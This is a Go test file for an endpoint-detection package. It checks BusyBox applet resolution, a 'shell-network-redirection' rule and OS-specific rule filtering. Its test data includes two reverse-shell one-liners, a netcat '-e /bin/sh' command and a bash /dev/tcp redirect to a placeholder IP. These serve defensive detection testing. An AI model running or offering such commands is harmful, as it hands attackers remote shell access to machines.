// SPDX-License-Identifier: LicenseRef-Zyvor-Production-2.0
package edr

import (
	"testing"
	"time"
)

func TestAppletExecutable(t *testing.T) {
	for _, c := range []struct{ exe, cmd, want string }{
		{"/bin/busybox", "sh -c true", "/bin/sh"},
		{"/bin/busybox", "-ash", "/bin/ash"},
		{"/bin/busybox", "/bin/busybox nc -e /bin/sh h 1", "/bin/nc"},
		{"/bin/busybox", "busybox", "/bin/busybox"},
		{"/bin/busybox", "", "/bin/busybox"},
		{"/usr/bin/bash", "sh", "/usr/bin/bash"},
	} {
		if got := appletExecutable(c.exe, c.cmd); got != c.want {
			t.Errorf("%q %q = %q, want %q", c.exe, c.cmd, got, c.want)
		}
	}
}

func TestShellRulesSeeBusyBox(t *testing.T) {
	found := Detect(Event{Time: time.Now(), Host: "h", PID: 1, OS: "linux", Executable: "/bin/busybox",
		Command: "sh -c sh -i >& /dev/tcp/192.0.2.1/4444 0>&1"})
	for _, f := range found {
		if f.Rule == "shell-network-redirection" {
			if f.Evidence.Executable != "/bin/busybox" {
				t.Fatalf("evidence must keep the real program: %s", f.Evidence.Executable)
			}
			return
		}
	}
	t.Fatalf("no shell-network-redirection: %+v", found)
}

func TestOtherSystemsRulesSkipLinux(t *testing.T) {
	for _, c := range []struct {
		rule, event string
		want        bool
	}{
		{"macos", "linux", false}, {"windows", "linux", false}, {"linux", "linux", true}, {"any", "linux", true},
		{"macos", "darwin", true}, {"macos", "", true},
	} {
		if got := ruleAppliesToOS(c.rule, c.event); got != c.want {
			t.Errorf("rule %s event %q = %v", c.rule, c.event, got)
		}
	}
	if eventOS("/proc") != "linux" {
		t.Error("a /proc tree must be marked linux")
	}
}
